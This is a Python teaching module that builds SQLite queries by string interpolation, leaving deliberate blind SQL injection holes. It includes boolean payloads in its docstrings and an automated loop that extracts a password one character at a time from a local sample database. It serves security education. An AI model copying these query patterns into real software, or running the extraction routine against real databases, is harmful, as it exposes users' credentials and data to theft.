"""
Blind SQL Injection Examples
Demonstrates blind SQL injection vulnerabilities.

⚠️ WARNING: VULNERABLE CODE - FOR EDUCATIONAL PURPOSES ONLY ⚠️
"""

import sqlite3
from pathlib import Path


class BlindSQLInjection:
    """
    Demonstrates blind SQL injection vulnerability.

    VULNERABILITY: Boolean-based blind SQL injection
    ATTACK VECTOR: Information extraction through true/false responses
    """

    def __init__(self, db_path=None):
        if db_path is None:
            db_path = Path(__file__).parent.parent.parent / "data" / "sample.db"
        self.db_path = str(db_path)

    def check_user_exists(self, username):
        """
        VULNERABLE: Checks if user exists with blind SQL injection vulnerability.

        Example exploit:
            username = "admin' AND '1'='1"  -> Returns True (user exists)
            username = "admin' AND '1'='2"  -> Returns False

            More complex:
            username = "admin' AND (SELECT LENGTH(password) FROM users WHERE username='admin') > 5 AND '1'='1"

        This allows attackers to extract information character by character.
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()

        # VULNERABLE: Boolean-based blind injection
        query = f"SELECT * FROM users WHERE username = '{username}'"

        print(f"[VULNERABLE] Executing query: {query}")

        try:
            cursor.execute(query)
            result = cursor.fetchone()
            conn.close()

            # Only returns True/False - no data shown
            return result is not None
        except sqlite3.Error as e:
            conn.close()
            # Error suppression helps blind injection
            return False

    def verify_credentials(self, username, password):
        """
        VULNERABLE: Verifies credentials with blind SQL injection.

        Example exploit:
            username = "admin' AND SUBSTR(password, 1, 1) = 'a' AND '1'='1"

        This allows password extraction one character at a time.
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()

        # VULNERABLE: Returns only boolean result
        query = f"SELECT COUNT(*) FROM users WHERE username = '{username}' AND password = '{password}'"

        print(f"[VULNERABLE] Executing query: {query}")

        try:
            cursor.execute(query)
            result = cursor.fetchone()
            conn.close()
            return result[0] > 0
        except sqlite3.Error:
            conn.close()
            return False

    def check_product_availability(self, product_id):
        """
        VULNERABLE: Checks product availability with blind SQL injection.

        Example exploit:
            product_id = "1 AND (SELECT COUNT(*) FROM users) > 5"

        This can be used to infer database structure and content.
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()

        # VULNERABLE: Numeric blind injection
        query = f"SELECT stock FROM products WHERE id = {product_id} AND stock > 0"

        print(f"[VULNERABLE] Executing query: {query}")

        try:
            cursor.execute(query)
            result = cursor.fetchone()
            conn.close()
            return result is not None
        except sqlite3.Error:
            conn.close()
            return False


def extract_password_blind(target_username="admin"):
    """
    Demonstrates how to extract password using blind SQL injection.
    This simulates an attacker's technique.
    """
    print(f"\n[ATTACK SIMULATION] Extracting password for user '{target_username}'")
    print("-" * 70)

    blind = BlindSQLInjection()
    password = ""
    charset = "abcdefghijklmnopqrstuvwxyz0123456789_"

    # First, determine password length
    print("\n  Step 1: Determining password length...")
    password_length = 0
    for length in range(1, 20):
        payload = f"{target_username}' AND LENGTH(password) = {length} AND '1'='1"
        if blind.check_user_exists(payload):
            password_length = length
            print(f"  Found password length: {length}")
            break

    if password_length == 0:
        print("  Could not determine password length")
        return None

    # Extract password character by character
    print(f"\n  Step 2: Extracting password ({password_length} characters)...")
    for position in range(1, password_length + 1):
        for char in charset:
            payload = f"{target_username}' AND SUBSTR(password, {position}, 1) = '{char}' AND '1'='1"
            if blind.check_user_exists(payload):
                password += char
                print(f"  Position {position}: '{char}' -> Current password: {password}")
                break

    print(f"\n  ✓ Extracted password: '{password}'")
    return password


def demonstrate_blind_sqli():
    """Demonstrates blind SQL injection attacks."""
    print("\n" + "="*70)
    print("BLIND SQL INJECTION DEMONSTRATION")
    print("="*70)

    blind = BlindSQLInjection()

    # 1. Basic Boolean-Based Blind Injection
    print("\n[1] Boolean-Based Blind SQL Injection")
    print("-" * 70)

    print("\n  Normal check:")
    exists = blind.check_user_exists("admin")
    print(f"  admin exists: {exists}")

    print("\n  Injection to confirm TRUE condition:")
    exists = blind.check_user_exists("admin' AND '1'='1")
    print(f"  admin' AND '1'='1 exists: {exists}")

    print("\n  Injection to confirm FALSE condition:")
    exists = blind.check_user_exists("admin' AND '1'='2")
    print(f"  admin' AND '1'='2 exists: {exists}")

    # 2. Information Extraction
    print("\n[2] Information Extraction via Blind Injection")
    print("-" * 70)

    print("\n  Check if password length > 5:")
    payload = "admin' AND LENGTH(password) > 5 AND '1'='1"
    exists = blind.check_user_exists(payload)
    print(f"  Result: {exists}")

    print("\n  Check if password length > 15:")
    payload = "admin' AND LENGTH(password) > 15 AND '1'='1"
    exists = blind.check_user_exists(payload)
    print(f"  Result: {exists}")

    print("\n  Check first character of password:")
    payload = "admin' AND SUBSTR(password, 1, 1) = 'a' AND '1'='1"
    exists = blind.check_user_exists(payload)
    print(f"  First char is 'a': {exists}")

    # 3. Full Password Extraction
    print("\n[3] Complete Password Extraction")
    print("-" * 70)
    extracted = extract_password_blind("admin")

    # 4. Database Enumeration
    print("\n[4] Database Structure Enumeration")
    print("-" * 70)

    print("\n  Check if users table has > 3 records:")
    payload = "1 AND (SELECT COUNT(*) FROM users) > 3"
    result = blind.check_product_availability(payload)
    print(f"  Result: {result}")

    print("\n  Check if specific user exists:")
    payload = "1 AND (SELECT COUNT(*) FROM users WHERE username='admin') > 0"
    result = blind.check_product_availability(payload)
    print(f"  admin user exists: {result}")

    print("\n" + "="*70)


if __name__ == "__main__":
    demonstrate_blind_sqli()
